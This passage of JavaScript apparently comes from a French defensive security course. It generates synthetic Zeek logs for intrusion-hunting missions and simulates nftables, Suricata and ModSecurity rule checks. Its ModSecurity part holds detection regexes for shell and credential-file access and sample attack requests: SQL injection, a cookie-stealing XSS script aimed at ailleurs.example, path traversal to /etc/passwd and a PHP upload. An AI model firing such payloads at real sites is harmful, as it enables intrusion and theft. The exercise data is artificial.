X.SAINS2 = [['10.10.20.45', '198.51.100.20'], ['10.10.20.60', '198.51.100.9']];
X.zeek2 = () => cache.z2 ||= (() => { // mission 2 : lundi 19 avril 2027
  const R = rng(419), B = { conn: [], dns: [], ssl: [] }, d0 = ep(2027, 4, 19, 0); bruit(B, R, d0, 90);
  const c = (t, s, d, p, dur, a, b, sv = 'ssl', pr = 'tcp', nom = '') => { const u = uid(R), sp = 49152 + Math.floor(R() * 16000); B.conn.push([t, u, s, sp, d, p, pr, sv, dur.toFixed(3), a, b, pr === 'udp' ? 'SF' : 'SF']); if (nom) B.ssl.push([t + .04, u, s, sp, d, p, 'TLSv13', nom]); };
  for (let i = 0; i < 96; i++) c(d0 + 300 + i * 900 + R() * 8, '10.10.30.62', '198.51.100.88', 443, .4 + R() * .2, 612, 1180, 'ssl', 'tcp', 'affichage-cloud.example'); // l'écran
  for (let i = 0; i < 144; i++) c(d0 + 60 + i * 600 + R() * 2, '10.10.20.45', '198.51.100.20', 443, .2 + R() * .1, 430, 890, 'ssl', 'tcp', 'supervision.ondalis.example'); // supervision, sous contrat
  c(d0 + 3600 + 412, '10.10.20.60', '198.51.100.9', 443, 4102.2, 41238811904, 9120344, 'ssl', 'tcp', 'sauvegarde.ondalis.example');
  for (let i = 0; i < 6; i++) c(d0 + 12.4 * 3600 + i * 340, '10.10.10.34', '203.0.113.77', 443, 300 + R() * 30, 512000000 + Math.floor(R() * 2e7), 41000 + Math.floor(R() * 9000), 'ssl', 'tcp', 'stockage-libre.example');
  for (let i = 0; i < 40; i++) { const t = d0 + 6 * 3600 + i * 1500 + R() * 200; c(t, '10.10.30.70', '192.0.2.8', 53, .02, 44, 60, 'dns', 'udp'); B.dns.push([t, uid(R), '10.10.30.70', 40000 + i, '192.0.2.8', 53, 'udp', ['maj-ecrans.example', 'jeux-mobiles.example', 'video.club-tv.example'][i % 3], 'A', 'NOERROR']); }
  const hx = n => Array.from({ length: n }, () => '0123456789abcdef'[Math.floor(R() * 16)]).join('');
  for (let i = 0; i < 160; i++) B.dns.push([d0 + 2 * 3600 + i * 14 + R() * 3, uid(R), '10.10.20.25', 41000 + i, '10.10.20.53', 53, 'udp', hx(48) + '.n' + i + '.notes-partage.example', 'TXT', 'NOERROR']);
  for (let i = 0; i < 70; i++) B.dns.push([d0 + 8 * 3600 + R() * 36000, uid(R), ['10.10.10.21', '10.10.10.22', '10.10.10.41', '10.10.10.52'][i % 4], 42000 + i, '10.10.20.53', 53, 'udp', hx(40) + '.v3.avqs.example', 'A', 'NOERROR']);
  return { 'conn.log': zeek('conn', B.conn, '2027-04-19'), 'dns.log': zeek('dns', B.dns, '2027-04-19'), 'ssl.log': zeek('ssl', B.ssl, '2027-04-19') };
})();
X.VRAI6 = ['10.10.10.52', '10.10.30.31', '10.10.20.40'];
X.zeek6 = () => cache.z6 ||= (() => { // mission 6 : lundi 24 au dimanche 30 mai 2027
  const R = rng(524), B = { conn: [], dns: [], ssl: [], http: [] }, d0 = ep(2027, 5, 24, 0); bruit(B, R, d0, 60);
  const h = (t, s, d, m, host, uri, ua, st = 200) => { const u = uid(R), sp = 49152 + Math.floor(R() * 16000); B.http.push([t, u, s, sp, d, 80, m, host, uri, ua, st]); B.conn.push([t, u, s, sp, d, 80, 'tcp', 'http', '0.310', 700, 1200, 'SF']); B.dns.push([t - .02, uid(R), s, sp - 2, '10.10.20.53', 53, 'udp', host, 'A', 'NOERROR']); };
  const UAB = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)', UAM = 'OfficeSync/2.1';
  for (let i = 0; i < 34; i++) { h(d0 + 9 * 3600 + i * 3600 * 3.1 + R() * 90, '10.10.10.52', '198.51.100.140', 'POST', 'billet-promo.example', '/sync/v2/etat?p=' + i, UAM); h(d0 + 11 * 3600 + i * 3600 * 3.2 + R() * 90, '10.10.30.31', '203.0.113.91', 'POST', 'agenda-loisir.example', '/sync/v2/etat?p=' + i, UAM); }
  for (let i = 0; i < 12; i++) h(d0 + 30 * 3600 + i * 3600 * 9 + R() * 90, '10.10.20.40', '192.0.2.199', 'POST', 'police-web.example', '/sync/v2/etat?p=' + i, UAM);
  for (let i = 0; i < 46; i++) h(d0 + R() * 6 * 86400, ['10.10.10.21', '10.10.10.22', '10.10.10.34', '10.10.10.41'][i % 4], ['198.51.100.60', '203.0.113.140'][i % 2], 'GET', ['cdn-photo.example', 'www.presse-sport.example'][i % 2], ['/img/', '/article/'][i % 2] + Math.floor(R() * 900), UAB);
  for (let i = 0; i < 9; i++) h(d0 + 20 * 3600 + i * 40000, '10.10.10.21', '198.51.100.71', 'POST', 'bureautique.example', '/sync/v2/documents', 'OfficeSync/3.0 (contrat Aurora)');
  return { 'conn.log': zeek('conn', B.conn, '2027-05-24'), 'dns.log': zeek('dns', B.dns, '2027-05-24'), 'http.log': zeek('http', B.http, '2027-05-24') };
})();
X.VRAI8 = { balise: ['10.10.30.64', '198.51.100.140'], touches: ['10.10.10.41', '10.10.30.64'] };
X.zeek8 = () => cache.z8 ||= (() => { // mission 8 : samedi 12 juin 2027, jusqu'à 19 h
  const R = rng(612), B = { conn: [], dns: [], ssl: [] }, d0 = ep(2027, 6, 12, 0); bruit(B, R, d0, 50);
  const c = (t, s, d, p, a, b) => B.conn.push([t, uid(R), s, 49152 + Math.floor(R() * 16000), d, p, 'tcp', 'ssl', '0.420', a, b, 'SF']), q = (t, s, n) => B.dns.push([t, uid(R), s, 45000, '10.10.20.53', 53, 'udp', n, 'A', 'NOERROR']);
  for (let i = 0; i < 23; i++) c(d0 + 17 * 3600 + 300 + i * 300 + R() * 2, '10.10.30.64', '198.51.100.140', 443, 640, 1210);
  for (let i = 0; i < 60; i++) ['61', '62', '63', '64'].forEach(k => i % 2 && c(d0 + 17 * 3600 + i * 120 + R() * 4, '10.10.30.' + k, '10.10.30.10', 8443, 310, 2200));
  q(d0 + 16.9 * 3600, '10.10.30.64', 'billet-gala.example'); q(d0 + 11.3 * 3600, '10.10.10.41', 'billet-gala.example'); q(d0 + 15 * 3600, '10.10.10.22', 'billetterie-gala.example'); q(d0 + 15.2 * 3600, '10.10.10.34', 'billetterie-gala.example');
  return { 'conn.log': zeek('conn', B.conn, '2027-06-12'), 'dns.log': zeek('dns', B.dns, '2027-06-12'), 'ssl.log': zeek('ssl', B.ssl, '2027-06-12') };
})();

// ------------------------------------------------------------------ flux rejoués contre un jeu de règles nftables
X.FLUX2 = [
  ['oui', 'Navigation d\'un poste', '10.10.10.21', '203.0.113.140', 'tcp', 443], ['oui', 'Navigation du poste de paie', '10.10.10.34', '198.51.100.52', 'tcp', 443], ['oui', 'Le résolveur interroge Internet', '10.10.20.53', '192.0.2.53', 'udp', 53],
  ['oui', 'Supervision vers Ondalis', '10.10.20.45', '198.51.100.20', 'tcp', 443], ['oui', 'Sauvegarde vers Ondalis', '10.10.20.60', '198.51.100.9', 'tcp', 443], ['oui', 'Mise à jour des écrans', '10.10.30.62', '192.0.2.44', 'tcp', 443],
  ['non', 'L\'écran vers son inconnu', '10.10.30.62', '198.51.100.88', 'tcp', 443], ['non', 'Un écran interroge un DNS du dehors', '10.10.30.70', '192.0.2.8', 'udp', 53], ['non', 'Le stockage en ligne', '10.10.10.34', '203.0.113.77', 'tcp', 443], ['non', 'Un poste envoie du courrier seul', '10.10.10.41', '192.0.2.200', 'tcp', 25], ['non', 'srv-docs sort sur le web', '10.10.20.25', '203.0.113.140', 'tcp', 443],
];
X.FLUX8 = [
  ['oui', 'Consignes vers AFF-TRIB-4', '10.10.30.64', '10.10.30.10', 'tcp', 8443], ['oui', 'Consignes vers AFF-TRIB-1', '10.10.30.61', '10.10.30.10', 'tcp', 8443], ['oui', 'Portique 7 vers son contrôleur', '10.10.30.27', '10.10.30.20', 'tcp', 443],
  ['non', 'AFF-TRIB-4 vers son maître', '10.10.30.64', '198.51.100.140', 'tcp', 443], ['non', 'AFF-TRIB-4 vers un autre inconnu', '10.10.30.64', '203.0.113.91', 'tcp', 443], ['non', 'AFF-TRIB-2 vers Internet', '10.10.30.62', '192.0.2.8', 'udp', 53],
];
X.FLUX7 = [
  ['oui', 'Journaux du leurre vers srv-log01', '10.10.60.90', '10.10.20.44', 'tcp', 6514], ['non', 'Du leurre vers Internet', '10.10.60.90', '203.0.113.91', 'tcp', 443], ['non', 'Du leurre vers srv-docs', '10.10.60.90', '10.10.20.25', 'tcp', 22], ['non', 'Du leurre vers l\'annuaire', '10.10.60.90', '10.10.20.10', 'tcp', 445], ['non', 'Du leurre vers srv-log01, en SSH', '10.10.60.90', '10.10.20.44', 'tcp', 22],
];
const ipn = s => { const m = /^(\d+)\.(\d+)\.(\d+)\.(\d+)$/.exec(s); return m && m.slice(1).every(z => z < 256) ? ((+m[1] << 24 | +m[2] << 16 | +m[3] << 8 | +m[4]) >>> 0) : null; };
const dans = (ip, r) => { const [a, b] = r.split('/'), n = b === undefined ? 32 : +b, x = ipn(ip), y = ipn(a); if (x === null || y === null) return false; const k = n === 0 ? 0 : (0xffffffff << (32 - n)) >>> 0; return ((x & k) >>> 0) === ((y & k) >>> 0); };
X.nft = txt => { // lit la partie de nftables utile au cours ; rend { ch } ou { e: [ligne, message] }
  const ch = {}, L = txt.replace(/\\\n/g, ' ').split('\n'), P = []; let i = 0, def = {}; const err = (n, m) => ({ e: [n + 1, m] });
  for (; i < L.length; i++) {
    let l = L[i].replace(/#.*$/, '').trim(); if (!l || l === 'flush ruleset') continue; const top = P[P.length - 1]; let m;
    if ((m = /^define\s+(\w+)\s*=\s*(.+)$/.exec(l))) { def[m[1]] = m[2]; continue; } l = l.replace(/\$(\w+)/g, (z, k) => def[k] || z);
    if (l === '}') { if (!P.length) return err(i, 'syntax error, unexpected \'}\''); P.pop(); continue; }
    if (!top) { if ((m = /^table\s+(inet|ip)\s+([\w-]+)\s*\{$/.exec(l))) { P.push('t'); continue; } return err(i, `syntax error, unexpected ${l.split(/\s/)[0]}`); }
    if (top === 't') { if ((m = /^chain\s+([\w-]+)\s*\{$/.exec(l))) { P.push(m[1]); ch[m[1]] = { r: [], pol: 'accept', hook: '' }; continue; } return err(i, `syntax error, unexpected ${l.split(/\s/)[0]}, expecting chain`); }
    const c = ch[top]; if ((m = /^type filter hook (forward|output|input) priority (?:filter|-?\d+)\s*;\s*(?:policy (accept|drop)\s*;?)?$/.exec(l))) { c.hook = m[1]; c.pol = m[2] || 'accept'; continue; } if ((m = /^policy (accept|drop)\s*;?$/.exec(l))) { c.pol = m[1]; continue; }
    const r = { c: [], act: '', log: null, t: l, n: i + 1 }; let s = l.replace(/;$/, '');
    while (s) {
      const set = '(\\{[^}]*\\}|[\\w./-]+)'; let q;
      if ((q = new RegExp('^ip (saddr|daddr) (!= )?' + set + '\\s*').exec(s)) || (q = new RegExp('^(?:tcp|udp|th) (dport) (!= )?' + set + '\\s*').exec(s)) || (q = new RegExp('^(?:meta l4proto|ip protocol)() (!= )?' + set + '\\s*').exec(s)) || (q = new RegExp('^ct (state) (!= )?([\\w,]+|\\{[^}]*\\})\\s*').exec(s))) {
        const v = q[3].replace(/[{}]/g, '').split(',').map(z => z.trim()).filter(Boolean), k = q[1] || 'proto'; if (!v.length) return err(i, 'syntax error, empty set'); if ((k === 'saddr' || k === 'daddr') && v.some(z => ipn(z.split('/')[0]) === null || +(z.split('/')[1] || 0) > 32)) return err(i, 'Could not resolve hostname: Name or service not known'); if (k === 'dport') { const N = { https: '443', http: '80', domain: '53', ssh: '22', smtp: '25' }; v.forEach((z, j) => { v[j] = N[z] || z; }); if (v.some(z => !/^\d+(-\d+)?$/.test(z))) return err(i, 'Could not resolve service: Servname not supported for ai_socktype'); r.c.push(['proto', [s.split(' ')[0]], false]); } r.c.push([k, v, !!q[2]]); s = s.slice(q[0].length); continue;
      }
      if ((q = /^(?:iif|oif|iifname|oifname) "?([\w.-]+)"?\s*/.exec(s))) { r.c.push(['if', [q[1]], false]); s = s.slice(q[0].length); continue; }
      if ((q = /^log(?: prefix "([^"]*)")?(?: level \w+)?\s*/.exec(s))) { r.log = q[1] || ''; s = s.slice(q[0].length); continue; } if ((q = /^(counter|comment "[^"]*"|limit rate [\w/]+)\s*/.exec(s))) { s = s.slice(q[0].length); continue; }
      if ((q = /^(accept|drop|reject)\b\s*/.exec(s))) { r.act = q[1]; s = s.slice(q[0].length); if (s && !/^comment/.test(s)) return err(i, `syntax error, unexpected ${s.split(/\s/)[0]}, expecting newline`); continue; } return err(i, `syntax error, unexpected ${s.split(/\s/)[0]}`);
    }
    c.r.push(r);
  }
  if (P.length) return err(L.length - 1, 'syntax error, unexpected end of file'); if (!Object.keys(ch).length) return err(0, 'aucune chaîne dans ce fichier'); return { ch };
};
X.passe = (rs, hook, f) => { // f : [_, _, src, dst, proto, port] ; premier verdict trouvé
  const c = Object.values(rs.ch).find(z => z.hook === hook); if (!c) return { v: 'accept', log: false, r: null }; let log = false;
  for (const r of c.r) { const ok = r.c.every(([k, v, neg]) => { const t = k === 'saddr' ? v.some(z => dans(f[2], z)) : k === 'daddr' ? v.some(z => dans(f[3], z)) : k === 'proto' ? v.some(z => z === 'th' || z === f[4]) : k === 'dport' ? v.some(z => { const [a, b] = z.split('-').map(Number); return f[5] >= a && f[5] <= (b || a); }) : k === 'state' ? v.includes('new') : false; return neg ? !t : t; }); if (!ok) continue; if (r.log !== null) log = true; if (r.act) return { v: r.act === 'reject' ? 'drop' : r.act, log, r }; }
  return { v: c.pol, log, r: null };
};
X.rejeuNft = (txt, F, hook) => { const rs = X.nft(txt); if (rs.e) return { e: rs.e }; const l = F.map(f => { const p = X.passe(rs, hook, f); return { f, p, ok: (p.v === 'accept') === (f[0] === 'oui') }; }); return { l, ok: l.every(z => z.ok), log: l.filter(z => z.f[0] === 'non').every(z => z.p.log), pol: (Object.values(rs.ch).find(z => z.hook === hook) || {}).pol }; };

// ------------------------------------------------------------------ règles Suricata
X.surLire = txt => { const o = [], e = []; txt.replace(/\\\n\s*/g, ' ').split('\n').forEach((l, i) => { l = l.trim(); if (!l || l[0] === '#') return; const m = /^(alert|drop|reject|pass)\s+(http|tcp|udp|dns|tls|ip)\s+(\S+)\s+(\S+)\s+(->|<>)\s+(\S+)\s+(\S+)\s*\((.*)\)$/.exec(l), bad = t => e.push({ n: i + 1, t, l }); if (!m) return bad('no rule options or malformed header'); const op = (m[8].match(/(?:"(?:\\.|[^"])*"|[^;"])+;/g) || []).map(z => z.slice(0, -1).trim()); if (!/;\s*$/.test(m[8])) return bad('no terminating ";" found'); const r = { act: m[1], pr: m[2], src: m[3], dst: m[6], ct: [], sid: 0, msg: '', n: i + 1 }; let buf = 'payload', ko = '';
  op.forEach(z => { const [k, ...q] = z.split(':'), v = q.join(':').trim(), s = /^(!?)"((?:\\.|[^"])*)"$/.exec(v); if (['http.uri', 'http.user_agent', 'http.method', 'http.host', 'dns.query', 'tls.sni'].includes(k)) buf = k; else if (k === 'content') { if (!s) ko = 'content : guillemets attendus'; else r.ct.push({ b: buf, neg: !!s[1], v: s[2], nc: false }); } else if (k === 'nocase') { if (r.ct.length) r.ct[r.ct.length - 1].nc = true; } else if (k === 'msg') r.msg = s ? s[2] : ''; else if (k === 'sid') r.sid = +v; else if (!['flow', 'rev', 'classtype', 'metadata', 'reference', 'threshold', 'priority', 'startswith', 'endswith', 'fast_pattern', 'target'].includes(k)) ko = `unknown rule keyword '${k}'`; else if (['startswith', 'endswith'].includes(k) && r.ct.length) r.ct[r.ct.length - 1][k] = true; });
  if (ko) return bad(ko); if (!r.sid) return bad('rule is missing a sid'); if (!r.msg) return bad('rule is missing a msg'); if (o.some(z => z.sid === r.sid)) return bad(`Duplicate signature sid ${r.sid}`); o.push(r); }); return { r: o, e }; };
X.surVoit = (r, q) => { // q : requête HTTP { s, d, host, uri, ua, m }
  if (r.pr !== 'http' && r.pr !== 'tcp') return false; const loc = a => a.startsWith('10.10.'), z = (t, a) => t === 'any' || t === '$HOME_NET' && loc(a) || t === '$EXTERNAL_NET' && !loc(a) || t.replace(/[[\]]/g, '').split(',').some(x => dans(a, x)); if (!z(r.src, q.s) || !z(r.dst, q.d) || !r.ct.length) return r.ct.length === 0 && z(r.src, q.s) && z(r.dst, q.d) && (r.src !== 'any' || r.dst !== 'any');
  return r.ct.every(c => { let v = { 'http.uri': q.uri, 'http.user_agent': q.ua, 'http.method': q.m, 'http.host': q.host, payload: `${q.m} ${q.uri} HTTP/1.1 Host: ${q.host} User-Agent: ${q.ua}` }[c.b]; if (v === undefined) return false; let w = c.v; if (c.nc) { v = v.toLowerCase(); w = w.toLowerCase(); } return (c.startswith ? v.startsWith(w) : c.endswith ? v.endsWith(w) : v.includes(w)) !== c.neg; });
};
const UAF = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)';
X.CAPT = { // deux captures d'essai de la mission 6
  'attaque.pcap': [['10.10.10.52', '198.51.100.140', 'POST', 'billet-promo.example', '/sync/v2/etat?p=3', 'OfficeSync/2.1'], ['10.10.30.31', '203.0.113.91', 'POST', 'agenda-loisir.example', '/sync/v2/etat?p=9', 'OfficeSync/2.1'], ['10.10.20.40', '192.0.2.199', 'POST', 'police-web.example', '/sync/v2/etat?p=1', 'OfficeSync/2.1'], ['10.10.10.41', '198.51.100.201', 'POST', 'promo-juin.example', '/sync/v2/etat?p=0', 'OfficeSync/2.1']],
  'normal.pcap': [['10.10.10.21', '198.51.100.71', 'POST', 'bureautique.example', '/sync/v2/documents', 'OfficeSync/3.0 (contrat Aurora)'], ['10.10.10.22', '203.0.113.140', 'GET', 'www.presse-sport.example', '/article/212', UAF], ['10.10.10.34', '198.51.100.52', 'POST', 'paie-ligne.example', '/depot/etat', UAF], ['10.10.10.21', '198.51.100.60', 'GET', 'cdn-photo.example', '/img/88', UAF], ['10.10.20.45', '10.10.20.40', 'GET', 'srv-app01', '/sync/v2/etat', 'check_http/v2.4']],
};
X.capt = (n, rs) => X.CAPT[n].map(([s, d, m, host, uri, ua], i) => ({ q: { s, d, m, host, uri, ua }, i, r: rs.filter(r => X.surVoit(r, { s, d, m, host, uri, ua })) }));

// ------------------------------------------------------------------ renseignement de la mission 6
X.FLUXTI = () => cache.ti ||= (() => { const R = rng(66), l = ['indicateur;type;source;confiance;vu_le;expire;note']; [['billet-promo.example', 'domaine', 'cercle', 90, '2027-05-20', '2027-08-20', 'campagne OfficeSync'], ['198.51.100.140', 'ip', 'cercle', 85, '2027-05-20', '2027-06-20', 'campagne OfficeSync'], ['agenda-loisir.example', 'domaine', 'public', 40, '2027-05-22', '2027-08-22', 'signalement unique'], ['cdn-photo.example', 'domaine', 'public', 80, '2027-05-11', '2027-08-11', 'hébergement partagé'], ['198.51.100.9', 'ip', 'public', 75, '2027-05-02', '2027-08-02', 'volume anormal'], ['203.0.113.140', 'ip', 'public', 70, '2026-08-01', '2026-11-01', 'ancien site piégé']].forEach(z => l.push(z.join(';'))); for (let i = 0; i < 44; i++) { const c = 20 + Math.floor(R() * 78), old = R() < .55; l.push([i % 3 ? `${['promo', 'jeu', 'colis', 'cadeau', 'suivi'][i % 5]}-${100 + Math.floor(R() * 800)}.example` : `192.0.2.${100 + i}`, i % 3 ? 'domaine' : 'ip', i % 4 ? 'public' : 'cercle', c, old ? '2026-0' + (3 + i % 6) + '-12' : '2027-05-0' + (1 + i % 9), old ? '2026-1' + (i % 3) + '-12' : '2027-08-0' + (1 + i % 9), ['hameçonnage', 'courrier indésirable', 'campagne inconnue'][i % 3]].join(';')); } return l.join('\n') + '\n'; })();
X.tiBons = () => X.FLUXTI().trim().split('\n').slice(1).map(l => l.split(';')).filter(z => +z[3] >= 70 && z[5] >= '2027-05-31' && !['cdn-photo.example', '198.51.100.9'].includes(z[0])).map(z => z[0]);

// ------------------------------------------------------------------ pare-feu applicatif de la mission 4 : ModSecurity et les règles génériques
const LIBSQL = v => /('|")\s*(or|and)\s+['"\d]|\bunion\s+(all\s+)?select\b.+--|;\s*drop\s+table/i.test(v);
X.CRS = {
  920350: ['Host header is a numeric IP address', 3, 1, q => /^\d+\.\d+\.\d+\.\d+$/.test(q.host) ? [['REQUEST_HEADERS:Host', q.host]] : []],
  913100: ['Found User-Agent associated with security scanner', 5, 1, q => /sqlmap|nikto|nessus/i.test(q.ua) ? [['REQUEST_HEADERS:User-Agent', q.ua]] : []],
  930120: ['OS File Access Attempt', 5, 2, q => arg(q, v => /etc\/passwd|\.htaccess|boot\.ini/i.test(v))],
  932160: ['Remote Command Execution: Unix Shell Code Found', 5, 2, q => arg(q, v => /\/bin\/(ba)?sh|\bcurl\s+http|\/dev\/tcp/i.test(v))],
  941100: ['XSS Attack Detected via libinjection', 5, 2, q => arg(q, v => /<script|onerror\s*=|javascript:/i.test(v))],
  941160: ['NoScript XSS InjectionChecker: HTML Injection', 5, 2, q => arg(q, v => /<(script|style|img|iframe|svg|link|form|a)\b/i.test(v))],
  942100: ['SQL Injection Attack Detected via libinjection', 5, 2, q => arg(q, LIBSQL)],
  942270: ['Looking for basic sql injection. Common attack string for mysql, oracle and others', 5, 2, q => arg(q, v => /union.*?select.*?from/i.test(v))],
};
const arg = (q, f) => Object.entries(q.args || {}).filter(([, v]) => f(v)).map(([k, v]) => ['ARGS:' + k, v]);
X.modLire = (conf, setup, av, ap) => { // rend l'état appliqué, ou une erreur de syntaxe
  const M = { eng: 'DetectionOnly', seuil: 5, pl: 1, sup: [], cib: [], tx: [], own: [], san: [], e: null }, un = t => t.replace(/\\\n\s*/g, ' ').split('\n').map(l => l.trim()).filter(l => l && l[0] !== '#');
  un(conf).forEach(l => { const m = /^SecRuleEngine\s+(\S+)$/i.exec(l); if (m) { if (!/^(on|off|detectiononly)$/i.test(m[1])) M.e ||= ['modsecurity.conf', l, `Invalid value for SecRuleEngine: ${m[1]}`]; M.eng = m[1].toLowerCase() === 'on' ? 'On' : m[1].toLowerCase() === 'off' ? 'Off' : 'DetectionOnly'; } });
  un(setup).forEach(l => { let m; if ((m = /inbound_anomaly_score_threshold=(\d+)/.exec(l))) M.seuil = +m[1]; if ((m = /tx\.paranoia_level=(\d)/.exec(l))) M.pl = +m[1]; });
  const ids = new Set(); const lire = (t, f) => { const l = un(t); for (let i = 0; i < l.length; i++) { let m, s = l[i];
    if ((m = /^SecRuleRemoveById\s+(.+)$/i.exec(s))) { m[1].replace(/"/g, '').split(/\s+/).forEach(z => M.sup.push(z)); continue; } if ((m = /^SecRuleUpdateTargetById\s+"?([\d-]+)"?\s+"?!([\w:.-]+)"?$/i.exec(s))) { if (f[0] === 'R' && f.includes('BEFORE')) { M.e ||= [f, s, 'Error parsing actions: la règle visée n\'est pas encore chargée. Cette directive va dans RESPONSE-999-EXCLUSION-RULES-AFTER-CRS.conf']; continue; } M.cib.push([m[1], m[2]]); continue; }
    if ((m = /^SecAction\s+"([^"]*)"$/i.exec(s)) || (m = /^SecRule\s+(\S+)\s+"([^"]*)"(?:\s+"([^"]*)")?$/i.exec(s))) { const sr = /^SecRule/i.test(s), av0 = M.own[M.own.length - 1], suite = sr && !!av0 && av0.chain && !av0.clos, act = sr ? m[3] || '' : m[1], id = (/\bid:'?(\d+)/.exec(act) || [])[1] || (suite ? av0.id : ''); if (suite) av0.clos = true; if (!id) { M.e ||= [f, s, 'ModSecurity: No action id present within the rule']; continue; } if (ids.has(id) && !suite) { M.e ||= [f, s, 'ModSecurity: Found another rule with the same id']; continue; } ids.add(id); const ph = (/\bphase:(\d)/.exec(act) || [, '2'])[1]; const san = /sanitiseArg:([\w.-]+)/.exec(act); if (san) { M.san.push(san[1]); }
      if (!sr) continue; const op = /^(!?)@(rx|streq|beginsWith|endsWith|contains|pm)\s+(.*)$/.exec(m[2]), t = op ? { neg: !!op[1], op: op[2], v: op[3] } : { neg: false, op: 'rx', v: m[2] }; if (t.op === 'rx') { try { new RegExp(t.v.replace(/\(\?i\)/g, '').replace(/\(\?i:/g, '(?:')); } catch (e) { M.e ||= [f, s, 'Error creating rule: Error compiling pattern']; continue; } } const ctl = [...act.matchAll(/ctl:ruleRemoveTargetById=([\d-]+);([\w:.-]+)/g)].map(z => [z[1], z[2]]), rem = [...act.matchAll(/ctl:ruleRemoveById=([\d-]+)/g)].map(z => z[1]), eng = /ctl:ruleEngine=(\w+)/.exec(act);
      M.own.push({ id, v: m[1], t, ph: +ph, deny: /\bdeny\b|\bblock\b/.test(act), st: +((/status:(\d+)/.exec(act) || [, 403])[1]), ctl, rem, eng: eng && eng[1], chain: /\bchain\b/.test(act), msg: (/msg:'([^']*)'/.exec(act) || [, ''])[1], bef: f.includes('BEFORE') }); continue; }
    M.e ||= [f, s, `Invalid command '${s.split(/\s/)[0]}', perhaps misspelled or defined by a module not included in the server configuration`]; } };
  lire(av, 'REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf'); lire(ap, 'RESPONSE-999-EXCLUSION-RULES-AFTER-CRS.conf'); return M;
};
const portee = (r, id) => { const [a, b] = String(r).split('-').map(Number); return +id >= a && +id <= (b || a); };
X.modJuge = (M, q) => { // une requête passe-t-elle ?
  const val = v => { const [k, a] = v.split(':'); if (/^REQUEST_URI$|^REQUEST_FILENAME$/.test(k)) return [k === 'REQUEST_FILENAME' ? q.uri.split('?')[0] : q.uri]; if (k === 'REQUEST_METHOD') return [q.m]; if (k === 'FILES') return q.fichier ? [q.fichier] : []; if (k === 'ARGS') return a ? (q.args || {})[a] !== undefined ? [q.args[a]] : [] : Object.values(q.args || {}); if (k === 'REMOTE_ADDR') return [q.ip || '203.0.113.50']; return []; };
  const vrai = r => val(r.v).some(x => { const { op, v, neg } = r.t; let y; if (op === 'rx') { const i = /\(\?i[:)]/.test(v); y = new RegExp(v.replace(/\(\?i\)/g, '').replace(/\(\?i:/g, '(?:'), i ? 'i' : '').test(x); } else y = { streq: x === v, beginsWith: x.startsWith(v), endsWith: x.endsWith(v), contains: x.includes(v), pm: v.split(/\s+/).some(z => x.toLowerCase().includes(z.toLowerCase())) }[op]; return y !== neg; });
  const tx = [], rm = []; let eng = M.eng, deny = null; M.own.forEach((r, i) => { if (i && M.own[i - 1].chain) return; const ok = vrai(r) && (!r.chain || (M.own[i + 1] && vrai(M.own[i + 1]))); if (!ok) return; const a = r.chain ? [r, M.own[i + 1]] : [r]; a.forEach(z => { if (r.bef) { tx.push(...z.ctl); rm.push(...z.rem); if (z.eng) eng = /^off$/i.test(z.eng) ? 'Off' : /^on$/i.test(z.eng) ? 'On' : 'DetectionOnly'; } if (z.deny) deny = z; }); });
  const al = []; let sc = 0; if (eng !== 'Off') Object.entries(X.CRS).forEach(([id, [msg, pts, ph, f]]) => { if (M.sup.some(z => portee(z, id)) || rm.some(z => portee(z, id))) return; const h = f(q).filter(([t]) => ![...M.cib, ...tx].some(([r, c]) => portee(r, id) && (c === t || c === 'ARGS'))); if (h.length) { sc += pts * h.length; al.push({ id, msg, ph, cible: h[0][0], val: h[0][1], sev: pts === 5 ? 'CRITICAL' : 'WARNING' }); } });
  if (deny) al.push({ id: deny.id, msg: deny.msg, cible: deny.v, val: q.fichier || '', sev: 'CRITICAL', own: true }); const bl = eng === 'On' && (!!deny || sc >= M.seuil); return { st: bl ? deny && sc < M.seuil ? deny.st : 403 : q.st || 200, bl, sc, al, eng };
};
X.REQ4 = {
  legit: [
    { n: 'Avis d\'un supporter anglais', m: 'POST', uri: '/boutique/avis', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { produit: '118', avis: 'Best night of the year: the Union could not select a better squad from Lyon' }, st: 201 },
    { n: 'Emma enregistre la lettre d\'information', m: 'POST', uri: '/admin/lettre', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { titre: 'Juin au stade', corps: '<h2>Le derby</h2><img src="/img/derby.jpg" alt="Le derby"><a href="/abonnement">S\'abonner</a>' } },
    { n: 'Achat d\'une écharpe', m: 'POST', uri: '/boutique/panier', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { produit: '204', qte: '2' }, st: 201 },
    { n: 'Connexion d\'un abonné', m: 'POST', uri: '/connexion', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { compte: 'elsa.test', motdepasse: 'Derby-2027-essai' } },
    { n: 'Photo d\'abonnement en JPEG', m: 'POST', uri: '/abonnement/photo', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { dossier: 'A-4410' }, fichier: 'portrait.JPG', st: 201 },
    { n: 'Sonde de supervision, par adresse', m: 'GET', uri: '/sante', host: '10.10.20.86', ua: 'check_http/v2.4', args: {} },
  ],
  attaque: [
    { n: 'Injection dans le numéro de produit', m: 'GET', uri: '/boutique/fiche', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { produit: '118 UNION SELECT nom,carte FROM clients' } },
    { n: 'Injection cachée dans un avis', m: 'POST', uri: '/boutique/avis', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { produit: '118', avis: 'x\' UNION SELECT compte,secret FROM comptes-- ' } },
    { n: 'Script dans un avis', m: 'POST', uri: '/boutique/avis', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { produit: '118', avis: '<script>document.location="https://ailleurs.example/"+document.cookie</script>' } },
    { n: 'Fausse page glissée dans le formulaire public', m: 'POST', uri: '/contact', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { corps: '<iframe src="https://ailleurs.example/connexion"></iframe>' } },
    { n: 'Lecture d\'un fichier du serveur', m: 'GET', uri: '/boutique/fiche', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { image: '../../../../etc/passwd' } },
    { n: 'Programme déposé comme photo', m: 'POST', uri: '/abonnement/photo', host: 'rec-boutique.aurora.local', ua: 'Mozilla/5.0', args: { dossier: 'A-4410' }, fichier: 'portrait.php' },
